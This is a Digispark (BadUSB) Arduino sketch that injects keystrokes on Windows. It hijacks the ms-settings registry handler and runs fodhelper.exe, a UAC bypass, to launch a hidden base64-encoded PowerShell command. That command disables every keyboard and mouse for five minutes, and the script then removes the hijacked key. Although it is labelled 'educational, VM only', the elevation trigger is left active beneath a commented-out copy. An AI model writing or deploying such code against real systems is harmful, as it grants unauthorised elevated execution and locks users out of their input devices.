#include "DigiKeyboard.h"

// ============================================================
// ⚠️ INPUT FREEZE — EDUCATIONAL USE ONLY — VM ONLY
//    REALLY disables ALL keyboards & mice for 5 minutes,
//    then automatically re-enables them. NO UAC prompt
//    (fodhelper bypass). Requires English (US) layout.
//    NOTE: may be patched on newest Win11 builds.
//    To disable execution, comment out runDlg("fodhelper.exe");
//
//    The Digispark itself is a keyboard -> it gets disabled
//    too, but the elevated script keeps running and restores
//    input after the timeout.
// ============================================================

// base64(UTF-16LE) of:
// Get-PnpDevice -Class Keyboard,Mouse|Disable-PnpDevice -Confirm:$false;
// sleep 300;
// Get-PnpDevice -Class Keyboard,Mouse|Enable-PnpDevice -Confirm:$false
#define PS_B64 "RwBlAHQALQBQAG4AcABEAGUAdgBpAGMAZQAgAC0AQwBsAGEAcwBzACAASwBlAHkAYgBvAGEAcgBkACwATQBvAHUAcwBlAHwARABpAHMAYQBiAGwAZQAtAFAAbgBwAEQAZQB2AGkAYwBlACAALQBDAG8AbgBmAGkAcgBtADoAJABmAGEAbABzAGUAOwBzAGwAZQBlAHAAIAAzADAAMAA7AEcAZQB0AC0AUABuAHAARABlAHYAaQBjAGUAIAAtAEMAbABhAHMAcwAgAEsAZQB5AGIAbwBhAHIAZAAsAE0AbwB1AHMAZQB8AEUAbgBhAGIAbABlAC0AUABuAHAARABlAHYAaQBjAGUAIAAtAEMAbwBuAGYAaQByAG0AOgAkAGYAYQBsAHMAZQA="

// Type string slowly — print() drops chars on long commands!
void typeStr(const char* s) {
  for (const char* p = s; *p; p++) {
    DigiKeyboard.write((uint8_t)*p);
    DigiKeyboard.delay(50);
  }
}

void runDlg(const char* cmd) {
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(1500);
  typeStr(cmd);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(2500);
}

bool done = false;

void setup() {
}

void loop() {
  if (!done) {
    DigiKeyboard.delay(2000);

    // Step 1: hijack ms-settings -> run hidden elevated PowerShell
    // (build the /d value without inner quotes: powershell -w h -enc <b64>)
    runDlg("reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /ve /d \"powershell -w h -enc " PS_B64 "\" /f");

    // Step 2: empty DelegateExecute (required for bypass)
    runDlg("reg add \"HKCU\\Software\\Classes\\ms-settings\\Shell\\Open\\command\" /v DelegateExecute /d \"\" /f");

    // Step 3: fodhelper auto-elevates -> input freeze starts, NO UAC
    // ⛔ THIS LINE TRIGGERS THE FREEZE — comment to disable:
    // runDlg("fodhelper.exe");
    runDlg("fodhelper.exe");

    // Step 4: cleanup the hijacked key
    DigiKeyboard.delay(10000);
    runDlg("reg delete \"HKCU\\Software\\Classes\\ms-settings\" /f");

    done = true;
  }
  DigiKeyboard.delay(1000);
}
